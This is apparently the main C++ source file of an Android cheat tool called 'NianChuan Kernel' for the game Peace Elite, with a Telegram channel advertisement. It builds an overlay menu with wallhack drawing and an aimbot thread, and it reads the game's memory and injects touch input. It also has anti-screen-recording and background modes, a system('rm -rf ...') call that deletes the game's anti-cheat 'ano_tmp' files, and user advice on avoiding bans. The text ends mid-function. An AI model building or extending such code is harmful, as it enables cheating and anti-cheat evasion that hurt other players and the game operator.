//NianChuan
//频道 @XIAOMODS520
#include <stdio.h>
#include <unistd.h>
#include <stdlib.h>
#include <fcntl.h>
#include <dirent.h>
#include <pthread.h>
#include <fstream>
#include <string.h>
#include <time.h>
#include <malloc.h>
#include <iostream>
#include <fstream>
#include "res/weiyan.h"//删除微验请删除这行代码
#include "res/cJSON.h"//删除微验请删除这行代码
#include "res/cJSON.c"//删除微验请删除这行代码
#include "res/Encrypt.h"//删除微验请删除这行代码
#include<iostream>
#include<ctime>
using namespace std;

#include <math.h>
#include <draw.h>
#include "Add/DataReader.h"
#include <TouchHelper.h>
#include "Android_draw/图片/touxiang.h"//主页头像
#include "Android_draw/图片/自瞄开.h"
#include "Android_draw/图片/背景图.h"//自瞄图片
#include "wanbai.hpp"//内置驱动
// #include "wanbai.h"//原来的多驱动如果你要的话，你就换回这个，上面注销掉。
#include "结构体.h" // 结构体
#include "云端频道验证.h" // 云端频道验证体
#include "物资.h"//物资类
#include "imgui_ui.h" //ui主要部分
// #include "Android_draw/图片调用.h"// 绘制手持图片请取消注释此行 1/7
// #include "手持图片.h" // 绘制手持图片请取消注释此行 2/7

//——————————————————————————————————————头文件部分结束
//采用 世界无敌傻B写法 抵御一切检测


// 打个广告
// IKUN内核[衍生]
// 全国榜一 榜二 万分战神 9000淘汰分 多省榜首 国服三战神权威代言内核 独家UI内置驱动 非市面泛滥二改源 独家触摸库 触摸自 瞄 绘 制流畅简洁 支持观战不绘 制自身队伍 无垃圾线性 主打一个美观高端 多有实力作者共同高费时间研发 项目网盘复制到浏览器打开
// https://www.123865.com/s/lgTBjv-ZvSBh
// 自愿捐赠:
// https://www.820faka.cn//links/BDFACB95

// 新增绘制内鬼 适配6.6 超广角 微加速[1.1] 录屏截屏功能 优化触摸库导致开枪卡帧
//嘻嘻




 // 在全局变量区域添加iOS风格按钮的样式变量
ImVec4 iOS_normal_color = ImVec4(0.0f, 0.47f, 1.0f, 1.0f); // iOS默认蓝色
ImVec4 iOS_pressed_color = ImVec4(0.0f, 0.35f, 0.8f, 1.0f); // 按下时颜色
float iOS_button_rounding = 10.0f; // 圆角大小
// iOS开关样式变量
ImVec4 iOS_switch_on_color = ImVec4(0.0f, 0.47f, 1.0f, 1.0f);  // 开启状态颜色
ImVec4 iOS_switch_off_color = ImVec4(0.76f, 0.77f, 0.78f, 1.0f); // 关闭状态颜色
ImVec4 iOS_switch_thumb_color = ImVec4(1.0f, 1.0f, 1.0f, 1.0f);  // 滑块颜色
float iOS_switch_height = 50.0f;  // 开关高度
float iOS_switch_width = 70.0f;   // 开关宽度
bool iOSSwitch(const char* label, bool* v) {
    ImGuiWindow* window = ImGui::GetCurrentWindow();
    if (window->SkipItems)
        return false;

    ImGuiContext& g = *GImGui;
    const ImGuiStyle& style = g.Style;
    const ImGuiID id = window->GetID(label);
    
    float height = iOS_switch_height;
    float width = iOS_switch_width;
    
    ImVec2 pos = window->DC.CursorPos;
    ImVec2 size = ImVec2(width, height);
    
    const ImRect total_bb(pos, pos + size);
    ImGui::ItemSize(total_bb, style.FramePadding.y);
    if (!ImGui::ItemAdd(total_bb, id))
        return false;
    
    bool hovered, held;
    bool pressed = ImGui::ButtonBehavior(total_bb, id, &hovered, &held);
    if (pressed) {
        *v = !(*v);
        ImGui::MarkItemEdited(id);
    }
    
    // 绘制开关背景
    ImU32 bg_color = *v ? ImGui::GetColorU32(iOS_switch_on_color) : ImGui::GetColorU32(iOS_switch_off_color);
    window->DrawList->AddRectFilled(total_bb.Min, total_bb.Max, bg_color, height * 0.5f);
    
    // 绘制滑块
    float thumb_radius = height * 0.5f - 2.0f;
    ImVec2 thumb_pos = *v ? ImVec2(pos.x + width - thumb_radius - 2.0f, pos.y + thumb_radius + 2.0f) 
                          : ImVec2(pos.x + thumb_radius + 2.0f, pos.y + thumb_radius + 2.0f);
    window->DrawList->AddCircleFilled(thumb_pos, thumb_radius, ImGui::GetColorU32(iOS_switch_thumb_color));
    
    // 绘制标签
    if (label[0] != '#') {
        ImGui::SameLine();
        ImGui::TextUnformatted(label);
    }
    
    return pressed;
} 
//控件设计

int PlayerId;
using namespace std;
timer RenderingFPS;
int intIo[10];//复选框
bool wzhz[50];//物资绘制
bool DrawIo[50];//绘制
float NumIo[50];//调节
bool 物资[50];//乐子
ImColor 物资颜色[50];
ImColor 绘制颜色[16]; //0触摸颜色12方框颜色34方框背景56射线78骨骼 (真人/人机)
float 绘制粗细[10]; //12方框粗细34射线粗细56骨骼粗细
float draw_style[20];//滑动条

float fwjl = NumIo[3]; // 自瞄用的，动态范围
DataReader reader;
ImTextureID logo_png, aim_png,beijingtu; //图片纹理 背景图的在内
Data lunxian; // 敌人及自身结构
WuziData wz; // 物资结构
string wht, flp;
// static bool isDown = false;

void Draw_Meun();
void AimBotAuto();
void NumIoLoad(const char *name);
void Draw_Main(ImDrawList *Draw);
void 启动和平精英() {
    string command = "am start -n com.tencent.tmgp.pubgmhd/com.epicgames.ue4.SplashActivity";
    system(command.c_str());
}

// //新增贝塞尔
// float 结果x;
// float 结果y;
// double tx = NumIo[5], ty = NumIo[6];

const char* color_codes[] = {
    "\033[31;1m", // 红色
    "\033[32;1m", // 绿色
    "\033[33;1m", // 黄色
    "\033[34;1m", // 蓝色
    "\033[35;1m", // 紫色
    "\033[36;1m"  // 青色
};
// 辅助函数：清除输入缓冲区
void clearInputBuffer() {
    cin.clear();
    cin.ignore(numeric_limits<streamsize>::max(), '\n');
}
// 统一输入验证函数
bool validateInput(const string& input, const vector<string>& validOptions) {
    string lowerInput = input;
    transform(lowerInput.begin(), lowerInput.end(), lowerInput.begin(), ::tolower);
    for (const auto& opt : validOptions) {
        if (lowerInput == opt) return true;
    }
    return false;
}


//————————————————————————————————————————————————定义类部分结束
//————————————————————————————————————————————————main函数部分开始,里面内容按照顺序执行
int main() {
const char* nobackground_path = "/sdcard/无后台";
if (access(nobackground_path, F_OK) == 0) {
    pid_t pid = fork();
    if (pid > 0) {
        exit(0); // 父进程退出
    } else if (pid == 0) {
        // 子进程继续
    } else {
        fprintf(stderr, "[+]无后台模式开启失败\n");
        exit(1);
    }
}

// 防录屏 - 根据/sdcard/防录屏文件存在性自动判断
const char* antirecord_path = "/sdcard/防录屏";
bool antiRecording = (access(antirecord_path, F_OK) == 0);

// 获取分辨率
screen_config(); 
init_screen_x = screen_x + screen_y;
init_screen_y = screen_y + screen_x;

// 初始化防录屏
if (!init_vulkan(init_screen_x, init_screen_y, antiRecording)) {
    exit(0);
}

/*


    //无后台模式
  while (true) {
        printf("\033[35;1m\n请输入: 1 [开启]，2 [关闭]   (y是开启，n是不开)\033[0m\n");
        printf("[—]是否开启无后台运行(尽量不用开)：");
        cin >> wht;

        if (validateInput(wht, {"1", "y", "2", "n"})) {
            if (wht == "1" || wht == "Y" || wht == "y") {
                pid_t pid = fork();
                if (pid > 0) {
                    exit(0); // 父进程退出
                } else if (pid == 0) {
                    break; // 子进程继续
                } else {
                    fprintf(stderr, "[+]开启无后台失败! 请尝试不开启\n");
                    exit(1);
                }
            } else { // 输入2/N
                break;
            }
        } else {
            printf("\033[35;1m**输入错误，请重新输入**\033[0m\n");
            clearInputBuffer();
        }
    }
    //获取分辨率
    screen_config(); 
    init_screen_x = screen_x + screen_y;
    init_screen_y = screen_y + screen_x;
    while (true) {
        printf("\033[37;1m[+]是否开启防录屏[1/2]：");
        cin >> flp;

        if (validateInput(flp, {"1", "y", "2", "n"})) {
            bool antiRecording = (flp == "1" || flp == "Y" || flp == "y");
            if (!init_vulkan(init_screen_x, init_screen_y, antiRecording)) {
                exit(0);
            }
            break;
        } else {
            printf("\033[35;1m输入错误，请重新输入\033[0m\n");
            clearInputBuffer();
        }
    }

*/

draw_style[10] = 1;
NumIoLoad("NianChuan配置");
	printf("\033[35;1m");		// 粉红色
	printf("\nWelcome NianChuan Kernel");
	printf("Telegram @XIAOMODS520");
printf("\n本辅助使用规则\n①拉闸自己去看是不是上巡查了\n②避免小白号 尽量40级以上\n③与之前数据不匹配 导致拉闸 比如 你之前每局杀5-6个 用辅助之后 每局杀10个以上 短时间技术提升 导致拉闸\n在此重审 辅助有风险 本辅助仅供Linux交流使用 如有侵权 联系删除\n请在24小时内删除本文件 否则后果自负\n如有侵权贵公司游戏环境 联系删除\n使用辅助所有后果 由使用者自行承担\n最终解释权归NianChuan所有\n联系方式 Telegram @XiaoChuan8886\n如您进入 默认同意本辅助使用规则");
	printf("\033[33;1m");		// 黄色
// 随机颜色
if (draw_style[10] == 1) {
printf("当前载入游戏: 和平精英\n");
printf("再次重申 本辅助仅限于Linux交流 请勿使用违法犯罪\n|||—>—>—>—>–>–>–>–>–>—>—>–>–>–>–>|||\n");

}




// 渲染初始化
ImGui_init();
// 触摸初始化
// tx = NumIo[5], ty = NumIo[6];
TouchScreenHandle();
// 自瞄线程
new thread(AimBotAuto);
// 音量键线程
new thread(音量键隐藏);
// 获取图片纹理
logo_png = VK.ImAgeHeadFile(touxiang, sizeof(touxiang));//头像
aim_png = VK.ImAgeHeadFile(自瞄开, sizeof(自瞄开));//自瞄按钮
beijingtu = VK.ImAgeHeadFile(背景图, sizeof(背景图));//背景图
// 加载枪械图片(); // 绘制手持图片请取消注释此行 3/7

// 初始化pfs
RenderingFPS.AotuFPS_init();
// 设置均和
RenderingFPS.setAffinity();

ImGui_ImplAndroid_NewFrame(init_screen_x, init_screen_y);

// 程序主循环
while (true) {
RenderingFPS.SetFps(NumIo[12]);
RenderingFPS.AotuFPS();

VK_Begin();
if (lunxian.pid > 0 && lunxian.libUE4 > 0)
Draw_Main(ImGui::GetForegroundDrawList());
Draw_Meun();
VK_End();      
}

// 清理资源
shutdown();
return 0;
}
 


//————————————————————————————————————————————————main函数部分结束

//NianChuan
//频道 @XIAOMODS520
//NianChuan
//频道 @XIAOMODS520//NianChuan
//频道 @XIAOMODS520//NianChuan
//频道 @XIAOMODS520//NianChuan
//频道 @XIAOMODS520//NianChuan
//频道 @XIAOMODS520//NianChuan
//频道 @XIAOMODS520//NianChuan
//频道 @XIAOMODS520//NianChuan
//频道 @XIAOMODS520//NianChuan
//频道 @XIAOMODS520//NianChuan
//频道 @XIAOMODS520//NianChuan
//频道 @XIAOMODS520//NianChuan
//频道 @XIAOMODS520//NianChuan
//频道 @XIAOMODS520//NianChuan
//频道 @XIAOMODS520//NianChuan
//频道 @XIAOMODS520//NianChuan
//频道 @XIAOMODS520//NianChuan
//频道 @XIAOMODS520

// 初始配置
void CleanData() {
绘制颜色[0] = ImColor(255, 0, 0, 150);
绘制颜色[1] = {1.0f,0.0f,0.0f,1.0f};
绘制颜色[2] = ImColor(255,255,255,255);
绘制颜色[3] = ImColor(0,0,0,25);
绘制颜色[4] = ImColor(0,0,0,0);
绘制颜色[5] = ImColor(255,0,0,255);
绘制颜色[6] = ImColor(255,255,255,255);
绘制颜色[7] = ImColor(255,0,0,255);
绘制颜色[8] = ImColor(255,255,255,255);
绘制粗细[1] = 1.0f;
绘制粗细[2] = 1.0f;
绘制粗细[3] = 0.5f;//射线
绘制粗细[4] = 0.5f;//射线
绘制粗细[5] = 2.0f;
绘制粗细[6] = 2.0f;
NumIo[1] = 300.0f;  
NumIo[2] = 400.0f;
NumIo[3] = 120.0f;
NumIo[4] = 15.0f;
NumIo[6] = 1400.0f;
NumIo[5] = 650.0f;
NumIo[7] = 300.0f;  
NumIo[8] = 0.0f;  
NumIo[9] = 3.5f; 
NumIo[10] = 0.0f;  
NumIo[11] = 600.0f;
NumIo[12] = 90;
NumIo[13] = 0.0f;
NumIo[14] = 1.5f;
NumIo[15] = 0.0f;
NumIo[16] = 100.0f;
NumIo[17] = 400.0f;
NumIo[9918] = 150.0f;
NumIo[20] = 0.0f;
NumIo[21] = 0.0f;
NumIo[22] = 1.0f;
NumIo[31] = 50;
NumIo[32] = 200;
draw_style[3] = 120;
draw_style[7] = 1;
draw_style[8] = 100;
draw_style[9] = 100;
draw_style[12] = 0;
DrawIo[40] = true;
NumIo[40] =0;
DrawIo[68] = DrawIo[67] = DrawIo[799] = false; 
}

// 一些函数的定义
#include "Android_draw/其他.h"
#define AIMBOT_SEPARATED
#include "Aim/Aim.h"
int AimCount, MaxPlayerCount, Gmin = -1;
float zm_x, zm_y;
bool IsAimLongAim = false;
char AimName[32];
Vec2 vpvp;
AimStruct Aim[100]; // 自瞄结构



// 绘图主函数
void Draw_Main(ImDrawList *Draw) {



// 自瞄方式
// 自瞄 圆圈 视角 框内
if (NumIo[40] == 0.0) {
    // 模式0：无操作
// } else if (NumIo[40] == 1.0) {
    // 模式1：中心圆圈+射线
    if (DrawIo[20] && lunxian.IsFiring == 1 && DrawIo[25] && Gmin != -1) {    
        Draw->AddCircle({screen_x / 2, screen_y / 2}, fwjl, ImColor(255, 255, 255, 255), 0, 3.0f);
    } else if (DrawIo[20]) {
        Draw->AddCircle({screen_x / 2, screen_y / 2}, NumIo[3], ImColor(255, 255, 255, 255), 0, 3.0f);
    }
    if (DrawIo[45] && Gmin != -1) {
        Draw->AddLine({screen_x / 2, screen_y / 2}, {vpvp.x, vpvp.y}, ImColor(255, 255, 255, 255), 2.5f);
    }
} else if (NumIo[40] == 1.0) {
    // 模式2：动态半径双圆圈
    if (DrawIo[20] && lunxian.IsFiring == 1 && DrawIo[25] && Gmin != -1) {
        Draw->AddCircle({vpvp.x, vpvp.y}, ImGui::GetIO().MouseWheel * 30 + 8, ImColor(255, 255, 0, 0), 0, 1.0f);
        Draw->AddCircle({screen_x / 2, screen_y / 2}, fwjl, ImColor(255, 255, 0, 0), 0, 3.0f);
    } else if (DrawIo[20] && Gmin != -1) {
        Draw->AddCircle({vpvp.x, vpvp.y}, NumIo[3], ImColor(255, 255, 255, 255));
    }
} else if (NumIo[40] == 3.0){
   	

    // 框内自瞄逻辑
    if (DrawIo[20] && lunxian.IsFiring == 1 && DrawIo[25] && Gmin != -1)
    {
        Draw->AddCircle({vpvp.x, vpvp.y}, ImGui::GetIO().MouseWheel * 30 + 8, ImColor(255, 255, 0, 0), 0, 1.0f);
        Draw->AddCircle({screen_x / 2, screen_y / 2}, fwjl, ImColor(255, 255, 0, 0), 0, 3.0f);
    }
    else if (DrawIo[20] && Gmin != -1)
    {
        Draw->AddCircle({vpvp.x, vpvp.y}, NumIo[3], ImColor(ImVec4(255 / 255.f, 255 / 255.f, 258 / 255.f, 1.0f)));
    }
}

 if (draw_style[10] == 1) {
#include "Android_draw/hook.h"

}

//骨骼节点开关选择
if (draw_style[91] == 0) {
DrawIo[9918] = false;
}
if (draw_style[91] == 1) {
DrawIo[9918] = true;
}

// 自瞄圆圈
if(DrawIo[45]){
if(DrawIo[20] && lunxian.TotalUp){
if (DrawIo[20] && lunxian.IsFiring == 1 && DrawIo[25]&&Gmin != -1) {
Draw->AddCircle({screen_x / 2, screen_y / 2}, fwjl, ImColor(255,160,122,255), 0, 2.5f);
}else if(DrawIo[20]) {
Draw->AddCircle({screen_x / 2, screen_y / 2}, NumIo[3], ImColor(255,255,255,255), 0, 2.5f); 
}
}
}
if(DrawIo[44]){
// 自瞄射线
if (Gmin != -1) {
Draw->AddLine({screen_x / 2, screen_y / 2}, {vpvp.x, vpvp.y}, ImColor(255,255,255,255), 3.0f);
}
}
// 触摸区域
// 触摸区域
if (DrawIo[21]) {
string ssf;  
ssf += "勿放控件，长按拖动\n确认好之后关闭即可";
auto textSize = ImGui::CalcTextSize(ssf.c_str(), 0, 32);
Draw->AddRectFilled({0,0}, {screen_x, screen_y},ImColor(0,0,0,110));
Draw->AddRectFilled({NumIo[6] - NumIo[7] / 2, screen_y - NumIo[5] + NumIo[7] / 2}, {NumIo[6] + NumIo[7] / 2, screen_y - NumIo[5] - NumIo[7] / 2}, 绘制颜色[0]); 
Draw->AddText(NULL, 32, {NumIo[6] - (textSize.x / 2), screen_y - NumIo[5]}, ImColor(255, 255, 255), ssf.c_str());
}


reader.loadDataFromFile("/data/自定义物资.txt");
//自定义物资
if (wzhz[2]) {
    reader.loadDataFromFile("/data/自定义物资.txt");
}



} //绘图函数结束


// static float 贝塞尔曲线动画速度;
// 线性插值
void 线性插值() {
Lerp(窗口x.beg, 窗口x.end, 0.111f);
Lerp(窗口y.beg, 窗口y.end, 0.1f);
Lerp(位置x.beg, 位置x.end, 0.05f);
Lerp(位置y.beg, 位置y.end, 0.1f);
Lerp(圆角值.beg, 圆角值.end, 0.1f);
Lerp(设置.beg, 设置.end, 0.06f);
Lerp(调色板.beg, 调色板.end, 0.06f);
Lerp(homepage, homepages, 0.06f);
Lerp(setup, setups, 0.08f);
Lerp(调色板页数.beg, 调色板页数.end, 0.04f);
Lerp(灵动岛宽度.beg, 灵动岛宽度.end, 0.125f);
Lerp(灵动岛高度s.beg, 灵动岛高度s.end, 0.1f);
Lerp(灵动岛高度x.beg, 灵动岛高度x.end, 0.1f);
Lerp(圆球.beg, 圆球.end, 0.15f);
Lerp(字体位置.beg, 字体位置.end, 0.155f);
Lerp(字体大小.beg, 字体大小.end, 0.155f);
}


void Draw_Meun() {


window_x = 1250.0f;
window_y = 700.0f;
灵动岛();
自瞄图片();
线性插值();
if (开关) {
窗口x.end = 1250.0f;
窗口y.end = 700.0f;
位置x.end = (float)screen_x/2 - (窗口x.beg - 设置.beg + 调色板.beg)/2;
位置y.end = (float)screen_y/2 - 窗口y.beg/2;
} else {
窗口x.end = 0;
窗口y.end = 0;
位置x.end = 0;
位置y.end = 0;
}
if (窗口x.beg < 50) windows = 0;else windows = 1;

//ImGui::SetNextWindowPos({位置x.beg, 位置y.beg}); //设置窗口位置 注释我就可以移动
ImGui::SetNextWindowSize(ImVec2(窗口x.beg - 设置.beg + 调色板.beg, 窗口y.beg)); //设置窗口的大小 
if (windows) {

zhu_set(); //主窗口设置
ImGui::Begin("汪汪", &window, /*ImGuiWindowFlags_NoMove | ImGuiWindowFlags_NoResize | */ImGuiWindowFlags_NoDecoration | ImGuiWindowFlags_AlwaysAutoResize );
ImGui::PopStyleVar(); // 恢复之前的圆角设置 
// ImGui::PopStyleColor(); //释放边框的颜色设置
aevrage_all = window_x / 6.302521f; 
aevrage_now = ImGui::GetWindowSize().x / 6.302521f; 
// aevrage_now = ImGui::GetWindowSize().x / 6.25f; 
tab0 = window_y * 0;
tab1  = window_y * 1;
tab2 = window_y * 2;
tab3 = window_y * 3;
tab4 = window_y * 4;

// 绘制第一个子窗口
if (window) {
// 背景图
        ImVec2 pos = ImGui::GetWindowPos();
        ImVec2 size = ImGui::GetWindowSize();
        ImGui::GetWindowDrawList()->AddImage(
            beijingtu,  // 这个是背景图
            pos,
            ImVec2(pos.x + size.x, pos.y + size.y)
        );

ImGui::SetCursorPos(ImVec2(15, 15));
ImGui::BeginChild("左侧标题栏", ImVec2(aevrage_now, 670), true);
DrawLogo(logo_png ,{ImGui::GetWindowPos().x + aevrage_now/1.944444f, ImGui::GetWindowPos().y + 90}, 85);
//减32是因为imgui控件每个间隔16像素
ImGui::SetCursorPosY(ImGui::GetCursorPosY() + 5); //设置光标位置
ImGui::Separator();
	// 保存原始样式
ImGui::PushStyleColor(ImGuiCol_Text, ImVec4(0.0f, 0.0f, 0.0f, 1.0f)); // 黑色字体
ImGui::PushStyleColor(ImGuiCol_Button, ImVec4(0.6f, 0.6f, 0.6f, 1.0f)); // 灰色背景
ImGui::PushStyleColor(ImGuiCol_ButtonHovered, ImVec4(0.7f, 0.7f, 0.7f, 1.0f)); // 悬停时稍亮
ImGui::PushStyleColor(ImGuiCol_ButtonActive, ImVec4(0.5f, 0.5f, 0.5f, 1.0f)); // 按下时稍暗
ImGui::PushStyleVar(ImGuiStyleVar_FrameRounding, 10.0f); // 圆角大小

if (ImGui::Button("主页", ImVec2(140, 66)))
{
    Tab = 0;					
}
ImGui::ItemSize(ImVec2(0, 2));
if (ImGui::Button("绘制", ImVec2(140, 66)))
{
    Tab = 1;					
}
ImGui::ItemSize(ImVec2(0, 2));
if (ImGui::Button("自瞄", ImVec2(140, 66)))
{
    Tab = 2;				
} 
ImGui::ItemSize(ImVec2(0, 2));
if (ImGui::Button("设置", ImVec2(140, 66)))
{
    Tab = 3;					
}
ImGui::ItemSize(ImVec2(0, 2));
if (ImGui::Button("基址", ImVec2(140, 66)))
{
    Tab = 4;					
}
ImGui::ItemSize(ImVec2(0, 2));
if (ImGui::Button("隐藏", ImVec2(140, 66)))
{
    开关 = false;
}

// 恢复原始样式
ImGui::PopStyleVar();
ImGui::PopStyleColor(4);
ImGui::EndChild(); 
    

    

if (Tab == 0) {
homepages = tab0;
设置.end = 0;
} else if (Tab == 1) {
homepages = tab1;
设置.end = 0;
} else if (Tab == 2) {
homepages = tab2;
设置.end = 0;
} else if (Tab == 3) {
homepages = tab3;
设置.end = 252.0f;
} else if (Tab == 4) {
homepages = tab4;
设置.end = 0;
}

// UI排版

ImGui::SetCursorPos(ImVec2(aevrage_now + 30, 15 + tab0 - homepage));
ImGui::BeginChild("主页，第一排，第一个", ImVec2(aevrage_now*3, 670), true); 
主页_1();
ImGui::EndChild();

ImGui::SetCursorPos(ImVec2(aevrage_now*4 + 45, 15 + tab0 - homepage));
ImGui::BeginChild("主页，第一排，第二个", ImVec2(aevrage_now*2, 670), true); 
主页_2();
ImGui::EndChild();

ImGui::SetCursorPos(ImVec2(aevrage_now + 30, 15 + tab1 - homepage));
ImGui::BeginChild("绘制，第一排，第一个", ImVec2(aevrage_now*3, 410), true); 
绘制_1();
ImGui::EndChild();


ImGui::SetCursorPos(ImVec2(aevrage_now*4 + 45, 15 + tab1 - homepage));
ImGui::BeginChild("绘制，第一排，第二个", ImVec2(aevrage_now*2, 320), true);
绘制_2();
ImGui::EndChild();


ImGui::SetCursorPos(ImVec2(aevrage_now + 30, 440 + tab1 - homepage));
ImGui::BeginChild("绘制，第二排，第一个", ImVec2(aevrage_now*3, 245), true, ImGuiWindowFlags_NoScrollbar);
绘制_3();
ImGui::EndChild();


ImGui::SetCursorPos(ImVec2(aevrage_now*4 + 45, 350 + tab1 - homepage));
ImGui::BeginChild("绘制，第二排，第二个", ImVec2(aevrage_now*2, 335), true, ImGuiWindowFlags_NoScrollbar);
绘制_4();
ImGui::EndChild();


ImGui::SetCursorPos(ImVec2(aevrage_now + 30, 15 + tab2 - homepage));
ImGui::BeginChild("自瞄，第一排，第一个", ImVec2(aevrage_now*3, 340), true, ImGuiWindowFlags_NoScrollbar);
自瞄_1();
ImGui::EndChild();


ImGui::SetCursorPos(ImVec2(aevrage_now*4 + 45, 15 + tab2 - homepage));
ImGui::BeginChild("自瞄，第一排，第二个", ImVec2(aevrage_now*2, 670), true);
自瞄_2();
ImGui::EndChild();


ImGui::SetCursorPos(ImVec2(aevrage_now + 30, 370 + tab2 - homepage));
ImGui::BeginChild("自瞄，第二排，第一个", ImVec2(aevrage_now*3, 315), true, ImGuiWindowFlags_NoScrollbar);
自瞄_3();
ImGui::EndChild();

设置_调色板_size = 调色板.beg / 4.5f;
ImGui::SetCursorPos(ImVec2(aevrage_now + 30, 15 + tab3 - homepage));
ImGui::BeginChild("设置", ImVec2(aevrage_all*4 - 设置_调色板_size, 670), true, ImGuiWindowFlags_NoScrollbar);
设置页面();
ImGui::EndChild();

ImGui::SetCursorPos(ImVec2(aevrage_all*5.03f - 设置_调色板_size / 3.2f, 15 + tab3 - homepage));
ImGui::BeginChild("设置2", ImVec2(aevrage_all*1.75f, 670), true, ImGuiWindowFlags_NoScrollbar);
设置_0();
ImGui::EndChild();

ImGui::SetCursorPos(ImVec2(aevrage_now + 30, 15 + tab4 - homepage));
ImGui::BeginChild("基址内存", ImVec2(aevrage_all*4 - 设置_调色板_size, 670), true, ImGuiWindowFlags_NoScrollbar);
基址();
ImGui::EndChild();
}
ImGui::End();
}
}
//——————————————————————————————————UI设计部分结束

//按钮位置调整
void 清理(){
system("rm -rf /data/user/0/com.tencent.tmgp.pubgmhd/files/ano_tmp");
system("rm -rf /data/data/com.tencent.tmgp.pubgmhd/files/ano_tmp");
}
void 主页_1() {
string bottomText = "NianChuan Kernel [@XIAOMODS520]"; // 示例文本
    auto bottomTextSize = ImGui::CalcTextSize(bottomText.c_str(), 0, 60); // 文本大小
    ImVec2 bottomTextPos((screen_x - bottomTextSize.x) / 2, screen_y - bottomTextSize.y - 10); // 文本位置，距离屏幕底部 10 像素
    ImColor bottomTextColor(0, 255, 0, 240); // 文本颜色为绿色
    ImGui::GetForegroundDrawList()->AddText(NULL, 30, bottomTextPos, bottomTextColor, bottomText.c_str());
   
#include "imgui.h"
#include <cmath> // 用于sin函数
#include <vector> // 用于存储颜色数组
#include <chrono> // 用于获取当前时间
#include <iomanip> // 用于格式化时间
#include <sstream> // 用于将时间转换为字符串

    static float time = 0.0f; // 静态变量用于记录时间
    time += ImGui::GetIO().DeltaTime; // 每帧更新时间

    // 定义一个颜色数组，包含20多种颜色
    const std::vector<ImVec4> colors = {
        ImVec4(1.0f, 0.0f, 0.0f, 1.0f),    // 红色
        ImVec4(1.0f, 0.5f, 0.0f, 1.0f),    // 橙色
        ImVec4(1.0f, 1.0f, 0.0f, 1.0f),    // 黄色
        ImVec4(0.0f, 1.0f, 0.0f, 1.0f),    // 绿色
        ImVec4(0.0f, 1.0f, 1.0f, 1.0f),    // 青色
        ImVec4(0.0f, 0.0f, 1.0f, 1.0f),    // 蓝色
        ImVec4(0.5f, 0.0f, 1.0f, 1.0f),    // 紫色
        ImVec4(1.0f, 0.0f, 1.0f, 1.0f),    // 粉红色
        ImVec4(1.0f, 0.75f, 0.8f, 1.0f),   // 浅粉色
        ImVec4(0.75f, 0.75f, 0.75f, 1.0f), // 灰色
        ImVec4(0.5f, 0.25f, 0.0f, 1.0f),   // 棕色
        ImVec4(0.0f, 0.5f, 0.5f, 1.0f),    // 浅青色
        ImVec4(0.5f, 0.5f, 0.0f, 1.0f),    // 橄榄绿
        ImVec4(0.0f, 0.75f, 0.25f, 1.0f),  // 森林绿
        ImVec4(0.25f, 0.0f, 0.5f, 1.0f),   // 深紫色
        ImVec4(0.75f, 0.0f, 0.25f, 1.0f),  // 深红色
        ImVec4(0.0f, 0.25f, 0.5f, 1.0f),   // 深蓝色
        ImVec4(0.25f, 0.5f, 0.0f, 1.0f),   // 深绿色
        ImVec4(0.5f, 0.0f, 0.25f, 1.0f),   // 深紫色
        ImVec4(0.0f, 0.5f, 0.75f, 1.0f),   // 深青色
        ImVec4(0.75f, 0.25f, 0.0f, 1.0f),  // 深橙色
        ImVec4(0.25f, 0.75f, 0.0f, 1.0f),  // 深黄色
        ImVec4(0.0f, 0.25f, 0.75f, 1.0f)   // 深青色
    };

    // 计算当前颜色的索引
    float index = fmod(time, colors.size());
    int current_index = static_cast<int>(index);
    int next_index = (current_index + 1) % colors.size();

    // 计算插值比例
    float t = index - static_cast<float>(current_index);

    // 插值计算当前颜色
    ImVec4 current_color = colors[current_index];
    ImVec4 next_color = colors[next_index];
    ImVec4 color = ImVec4(
        current_color.x + (next_color.x - current_color.x) * t,
        current_color.y + (next_color.y - current_color.y) * t,
        current_color.z + (next_color.z - current_color.z) * t,
        current_color.w);

    // 获取当前时间并格式化为字符串
    auto now = std::chrono::system_clock::now();
    auto now_time_t = std::chrono::system_clock::to_time_t(now);
    std::stringstream ss;
    ss << std::put_time(std::localtime(&now_time_t), "%Y-%m-%d %H:%M:%S"); // 格式化为 YYYY-MM-DD HH:MM:SS
    std::string current_time_str = ss.str();

    // 设置文本颜色并渲染文本
ImGui::PushStyleColor(ImGuiCol_Text, color);
CenteredText("      NianChuan Kernel", 1.5f);
ImGui::PopStyleColor();
ImGui::BeginChild("主页独白", ImVec2(ImGui::GetContentRegionAvail().x, 170), true, ImGuiWindowFlags_NoScrollbar);

    ImGui::PushStyleColor(ImGuiCol_Text, color);
    ImGui::Text("泥泞的路走出清晰的脚印\n各位苦厄难磨凌云志\nTG @XIAOMODS520", current_time_str.c_str());
    ImGui::PopStyleColor();

ImGui::EndChild();

ImGui::TextColored(ImColor(230, 0, 0,225), " 此辅助为公益辅助 仅限Linux交流 ");
ImGui::Text (" 帧率: %1.f   VK渲染耗时: %.3fms ", ImGui::GetIO().Framerate, ImGui::GetIO().DeltaTime * 1000.0f);
ImGui::Text (" 设备分辨率为: %dx%d", screen_x, screen_y);
if (lunxian.libUE4)
{
ImGui::TextColored(ImColor(0, 255, 0,225), " libUE4.so: 0x%lX -正常", lunxian.libUE4);
} else {
ImGui::TextColored(ImColor(255, 0, 0,225), " libUE4.so: 0x%lX -异常", lunxian.libUE4);
}


ImGui::TextColored(ImColor(230, 0, 0,225), " 游戏:");
// 和平精英按钮
ImGui::PushStyleColor(ImGuiCol_Button, draw_style[10] == 1 ? 
    ImVec4(0.0f, 0.5f, 0.0f, 1.0f) :  // 选中状态颜色
    ImVec4(0.3f, 0.3f, 0.3f, 1.0f));  // 未选中状态颜色
if (ImGui::Button("和平精英##GameSelect", ImVec2(130, 50))) {
    draw_style[10] = 1;
    NumIoSave("NianChuan配置");  // 保存配置
}
ImGui::TextColored(ImColor(230, 0, 0,225), "演不演决定走的远不远");
ImGui::PopStyleColor();
}


void 主页_2() {
title("录制");
            ImGui::SameLine();
            ImGui::TextDisabled("(?)");
            if (ImGui::BeginItemTooltip())
            {
              ImGui::PushTextWrapPos(ImGui::GetFontSize() * 35.0f);
              ImGui::TextUnformatted(
              "tips:\n"
              "1.截屏录屏保存在/sdcard/目录下\n"
              "2.清理游戏数据是清理ano无危险\n");
              ImGui::PopTextWrapPos();
              ImGui::EndTooltip();
            }            

static float 录屏时长 = 30; // 默认时间为10秒
static atomic<bool> isRecording(false); // 全局变量
static float lp_beg, lp_end;
lp_beg += (lp_end - lp_beg) * (0.2f * speed); // 动画速率

SliderFloat("自定义录制秒数", &录屏时长, 1, 120,"%1.f");
